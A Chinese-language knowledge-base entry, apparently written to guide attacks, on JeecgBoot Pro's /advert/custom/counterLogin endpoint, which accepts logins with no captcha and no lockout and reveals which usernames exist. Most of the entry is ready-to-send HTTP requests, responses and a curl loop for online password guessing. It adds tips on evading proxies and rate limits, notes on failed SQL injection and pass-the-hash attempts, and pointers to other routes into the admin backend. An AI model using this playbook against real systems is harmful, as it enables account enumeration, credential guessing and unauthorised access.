# JeecgBoot Pro /jeecgboot/advert/custom/counterLogin —— 匿名无验证码 + 无失败锁定的在线口令猜测面

## 1. 漏洞要点

`POST /jeecgboot/advert/custom/counterLogin` 位于 Shiro 匿名白名单（广告投放模块的「手机号登录 / counter 登录」），
实现上直接接受 `username` / `password` 并执行真实口令校验：

- **不校验图形验证码**：请求体只有 username/password 就进入账号查询与口令比对；同控制器的
  `/advert/custom/login` 恒回「验证码无效」，两叶策略不一致。
- **不累计失败次数**：同一账号连续 15～38 次错误口令，响应始终是「用户名或密码错误」，
  从不返回主登录面的「该用户登录失败次数过多，请于10分钟后再次登录！」。
- **用户名存在性 oracle**：`该用户不存在，请注册`（111B）与 `用户名或密码错误`（105B）两态可分，
  且大小写不敏感（`qq001` 与 `QQ001` 命中同一行）。

## 2. 范围订正（重要，别再写成"超管 admin 可无限爆破"）

counterLogin 校验的是 **ad_custom 广告客户表**，不是 sys_user：

- `{"username":"admin"}` 回「用户名或密码错误」只说明 ad_custom 里有 admin 这一行，
  与 sys_user 的超管 admin 无关；
- 借此拿到的 token 打 `/jeecgboot/advert/custom/list` 仍是 `401 / 278B`
  「Authentication failed for token submission ...」（见 kb id=26646）；
- 所以本条的落点是 **advert 客户账号被无配额猜口令 + 被枚举**，不能直接换到管理后台权限，
  severity 定 **medium**。要打后台超管仍走 `/sys/login` 大小写分桶（kb 11390）或
  `/advert/custom/login` + OCR（kb 11393），或 JeecgBoot 的 openapi / loadDict 一族。

## 3. 前置条件

- 目标为 JeecgBoot Pro 3.9.x 且 advert 广告模块已启用。
  - 确认方式（零凭据）：`GET /jeecgboot/v3/api-docs`，在 `paths` 里搜 `advert/custom/counterLogin`。
- HTTP/HTTPS 可达，无需账号 / Cookie / Token / 验证码 / X-Sign。
- 前缀从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取，常见 `/jeecgboot`；猜 `/jeecg-boot`
  会命中 20085B 的 SPA 兜底 HTML（假 200）。
- 直连源站：`curl --noproxy '*'`；python 用 `requests.Session().trust_env=False`
  （或 urllib `ProxyHandler({})`）。走系统代理会拿到代理页伪装成 200，是本类第一误报源。

## 4. 复现步骤

### 4.1 对照：兄弟入口 `/advert/custom/login` 强制验证码

```http
POST /jeecgboot/advert/custom/login HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"username":"admin","password":"<PROBE_PW>"}
```

```json
{"code":500,"message":"验证码无效"}
```

### 4.2 门基线

```http
GET /jeecgboot/advert/custom/list HTTP/1.1
Host: <HOST>
```

```
401 / 93B  {"message":"token为空!"}
```

=> advert 的 GET 族仍在 Shiro token 门内，counterLogin 是白名单放行叶。

### 4.3 用户名存在性 oracle

```http
POST /jeecgboot/advert/custom/counterLogin HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"username":"zzprobe_nouser_x1","password":"x"}
```

```json
{"code":500,"message":"该用户不存在，请注册"}
```

对照存在账号（示例为某实例 ad_custom 中 del_flag=0 的客户号）：

```json
{"code":500,"message":"用户名或密码错误","result":null,"success":false}
```

字段缺失 ≠ 口令错：只传 `{"username":"<u>"}` 也回 105B，说明用户名匹配分支先于口令比对。
大小写不敏感：`{"username":"QQ001","password":"qq001"}` 同样回「用户名或密码错误」。

### 4.4 无失败锁定（连打 15 次以上不锁）

```bash
H='http://<HOST>'; P='/jeecgboot'
for i in $(seq 1 15); do
  curl -s -k --noproxy '*' -X POST "$H$P/advert/custom/counterLogin" \
    -H 'Content-Type: application/json' \
    -d '{"username":"<account>","password":"wrong_'"$i"'"}' ; echo
done
```

15/15 均回 `{"code":500,"message":"用户名或密码错误",...}`，从未出现「登录失败次数过多」。

### 4.5 同时刻主登录面已锁定（证明是绕过面）

```http
POST /jeecgboot/sys/login HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"username":"admin","password":"zzprobe_artex"}
```

```json
{"code":500,"message":"该用户登录失败次数过多，请于10分钟后再次登录！"}
```

## 5. 判据汇总

| # | 判据 | 成立含义 |
|---|------|----------|
| a | 已存在账号 → 「用户名或密码错误」；随机名 → 「该用户不存在，请注册」 | 用户名存在性 oracle 成立 |
| b | 同一账号 ≥15 次错误口令仍只回「用户名或密码错误」，无锁定文案 | counterLogin 无失败锁定 |
| c | 同一时刻 `/sys/login`、`/sys/mLogin` 对 admin 已回锁定 | 锁定只在主登录面生效，counterLogin 是绕过面 |

三条同时成立 = 该端点把 ad_custom 客户账号暴露为无配额、免 OCR 的在线口令猜测面。

## 6. 已证否的子方向（别重复试）

- **SQL 注入**：`{"username":"qq001'#","password":"..."}`、`{"username":"qq001' -- ","password":"..."}`
  均回「该用户不存在」→ 等值匹配、无注入。
- **Pass-the-Hash**：把 live 行 `password` 哈希（如 `82a591468864d7bf`）与 `salt`（如 `zPmOq3lY`）
  直填 password 字段，仍回「用户名或密码错误」→ 服务端在做盐哈希比对，不能直接送哈希。
- **拿 token 进后台**：见第 2 节，401/278B，阴性（kb 26646）。

## 7. 失败时的常见原因

- **回 HTML / 404**：advert 模块未启用，或路径被前端 SPA 回落成假 200。检查 `Content-Type` 与 JSON 可解析性。
- **回「该用户不存在，请注册」**：用户名不存在，不是锁定；换账号或先做枚举。
- **回「验证码无效」**：打错端点（`counterLogin` 不要验证码；`custom/login` 要）。
- **回「失败次数过多」**：该实例把 counterLogin 也接进了锁定（或你实际打的是 `/sys/login`）。
  本条根因不成立 → 改用 kb 11393（custom/login + OCR）或 kb 11390（sys/login 大小写变体分桶）。
- **高频后 502 / 连接重置**：WAF 或限流在挡速率，不是账号锁定。降速到 ≥1s/请求。

## 8. 同族条目

- kb 11393：`/advert/custom/login` 不套用失败锁定，但需 OCR 验证码。
- kb 11390：`/sys/login` 失败锁定按「原始用户名串」大小写分桶，可绕过。
- kb 26646：advert 客户 token 不能用于后台接口（阴性），本条范围订正的依据。
- kb 26643 / 18651：真正打通管理后台/任意 SQL 读取的入口（openapi/call、loadDict），
  垂直越权与数据库维度应走那两条，不要拿本条充数。